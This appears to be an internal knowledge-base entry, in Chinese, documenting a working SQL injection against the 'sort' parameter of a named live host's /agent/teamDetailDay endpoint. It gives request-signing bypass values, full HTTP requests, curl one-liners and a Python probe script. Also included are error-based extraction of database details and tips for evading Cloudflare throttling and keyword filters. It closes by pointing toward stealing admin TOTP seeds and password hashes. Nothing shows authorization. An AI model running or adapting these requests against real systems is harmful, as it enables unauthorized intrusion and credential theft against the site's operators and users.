# acc.iv7acc.com（IV7 备用账号网关）POST /agent/teamDetailDay sort ORDER BY 注入

> 同族通用打法见 KB `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（id 590）。
> 最接近的形态（Cloudflare 前置 + 根级 `/agent/*`）见 KB `rajluck-share-rxapq9cajg-agent-teamdetailday-sort-sqli`（id 716）。
> 本条只记录 **IV7 品牌备用网关 acc.iv7acc.com** 的实测事实与形态差异。

## 0. 一句话

`sort` 被原样拼进 `ORDER BY`，零凭据（query `sign=md5("")`、body `sign=md5("AUTO,<uid>,0")`）
即可用 `sort=desc'` 触发 500 + MySQL 1064 并回显完整 SQL 与 `/cc-account-api` 绝对路径；
`extractvalue` 走 XPATH 报错通道只读回读 version / database / schema 数。

## 1. 目标与形态

| 项 | 值 |
|---|---|
| 入口 | `https://acc.iv7acc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e` |
| 前置 | Cloudflare（本机 `curl --noproxy "*"` 直连即可回源，实测无需代理） |
| 路由形态 | 根级 `/agent/*`，**无 `/api` 前缀** |
| 同代码 | cc-account-api（webman/workerman + illuminate/database + PDO），源站目录 `/cc-account-api` |
| 后端 | MySQL **8.0.44**，当前库 **`p4_cc-pay-center`**，可见 schema 数 **6** |
| 实例判别 | `@@hostname` / `performance_schema.global_variables` 均被应用层过滤（200/53B 空 list），主机名未取到；`p4_*` 前缀指向既有 is7 租户库（`ip-172-30-0-250` 系），仅为前缀推断，未证实 |

## 2. 签名口径

```
query: ?sign=md5("")              = d41d8cd98f00b204e9800998ecf8427e   # 中间件不校验
body : sign=md5(f"{ms},{uid},{search}")
       例 md5("AUTO,64099670,0")  = 97b124c04a83cfde5404e85c185bafdc
```

`sort` 不在签名覆盖范围，只改 sort 不用重签。uid 无需真实存在。

## 3. 形态判定

```http
GET / HTTP/1.1
Host: acc.iv7acc.com
User-Agent: Mozilla/5.0
```

预期 `200 / 88B`：

```json
{"code":90,"msg":"System exception occurred, please contact customer service","data":{}}
```

`Server: cloudflare`。再打 `GET /zz9k2mx77`、`GET /api/system/getInfo` → 均 `200 / 31B
{"code":100,"msg":"","data":{}}` ⇒ 根级路由，接口路径用 `/agent/teamDetailDay`（**不要**加 `/api`）。

## 4. 复现请求

### 4.1 基线

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.iv7acc.com
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期 `200 / 53B`：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 4.2 注入判定（只改 sort）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: acc.iv7acc.com
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期 `500 / ~7634B`：

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ... near '' limit 10 offset 0' at line 1
in /cc-account-api/vendor/illuminate/database/Connection.php:423
SQL: select * from `operate_agent_summary_daily_1`
     where (`date` = 2026-11-06 and `uid` = 64099670)
     order by agent_level_1 desc' limit 10 offset 0
```

栈内另有 `app/logic/OperateAgentLogic.php:128`、`app/controller/AgentController.php:249`。

### 4.3 报错回读（只读）

```
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from information_schema.schemata)))
```

本实例实测回显：

```
'~8.0.44'
'~p4_cc-pay-center'
'~6'
```

实例主机名：`@@hostname` 与
`(select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1)`
**均返回 200/53B 空 list**（应用层关键字过滤），本条未取到。

URL 里请显式编码 `%27` / `%2C` / `%20`。

### 4.4 一键直连命令

```bash
# 基线：期望 200 53
curl -k --ssl-no-revoke --noproxy "*" -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://acc.iv7acc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc'

# 注入：期望 500 ~7634
curl -k --ssl-no-revoke --noproxy "*" -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://acc.iv7acc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc'

# 读数：grep XPATH
curl -k --ssl-no-revoke --noproxy "*" -s \
  -X POST 'https://acc.iv7acc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%2Cextractvalue(1%2Cconcat(0x7e%2Cversion()))&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc' \
  | grep -o "XPATH syntax error: '[^']*'"
```

### 4.5 Python 骨架

```python
import hashlib, requests

HOST = "https://acc.iv7acc.com"
URL  = HOST + "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False          # 绕本机 fake-IP / 环境代理
    s.proxies = {}               # 本实例直连可过 CF；被 1006 时再挂 socks5h
    r = s.post(URL, data=body, timeout=25)
    return r.status_code, len(r.content), r.text

print(probe("desc")[:2])                                              # (200, 53)
print(probe("desc'")[0])                                              # 500
print(probe("desc,extractvalue(1,concat(0x7e,version()))")[2][:300])  # '~8.0.44'
```

## 5. 判据 / 证伪

- 成立：基线 `200/53B`；`sort=desc'` → `500 + 1064`，且回显里能看到 `order by ... desc'` 的拼接痕迹。
- 读数成立：`version()` / `database()` / schema 计数三次结果稳定可重复。
- **不成立**：`sort=desc'` 仍返回 200 正常 list；或 extractvalue 无 `XPATH syntax error` 回显；
  或 `database()` 不是 `p4_cc-pay-center`（说明打到了别的实例或环境已变）。
- 误报排除：把 sort 换成不存在的列名，若响应与基线逐字节同形，说明该参数未进 SQL。

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 17B `error code: 1006` | 出口被 Cloudflare 节流。**本实例连续 3~4 发即触发**，换 `-x http://127.0.0.1:7890` 同样 1006 —— 属可恢复的出口节流形态（与 fact 45659 一致），等 ~10s 再用或换出口，**不是漏洞消失** |
| 404 / 548B nginx | 路径前缀错：本实例是根级 `/agent/*`，别加 `/api` |
| 400 sign err | body 的 sign 顺序必须是 `ms,uid,search`，且 query 侧要带 `sign=md5("")` |
| 200 空 list 以为无注入 | 被应用层黑名单静默回落（`@@` / `user()` / `load_file` 已知被拦）；先确认 `desc'` 能 500+1064 |
| 500 但无 SQL 回显 | 目标 debug 关闭；改布尔/时间盲，或放弃该点 |
| 只有 10 行 | 分页，按 `has_more=1` 递增 page |

## 7. 诚实边界

仅完成只读 SELECT/extractvalue 与无凭据 GET/POST；无写/DDL/DML/INTO OUTFILE、不堆叠语句、
未投业务数据、未尝试任何登录凭据。`@@hostname` 被过滤，实例主机名未取到，
`p4_*` 属于哪台 RDS 仅为库名前缀推断。后续若要取管理员 TOTP 种子/口令哈希，
按同族已验证条目（KB 636 / 640 / 643）的 `p*_cc-admin-api` 表路径继续，本条未做。